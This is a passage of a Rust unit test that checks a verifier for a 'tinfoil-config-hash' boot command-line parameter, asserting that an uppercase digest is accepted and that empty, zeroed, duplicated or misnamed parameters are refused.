        verify(&format!("tinfoil-config-hash={}", digest.to_uppercase())).unwrap();
        for cmdline in [
            String::new(),
            "readonly=on".to_owned(),
            format!("tinfoil-config-hash={}", "0".repeat(64)),
            format!("tinfoil-config-hash={digest} tinfoil-config-hash={digest}"),
            format!("xtinfoil-config-hash={digest}"),
        ] {
            assert!(verify(&cmdline).is_err(), "{cmdline:?} must be refused");
        }
    }
}
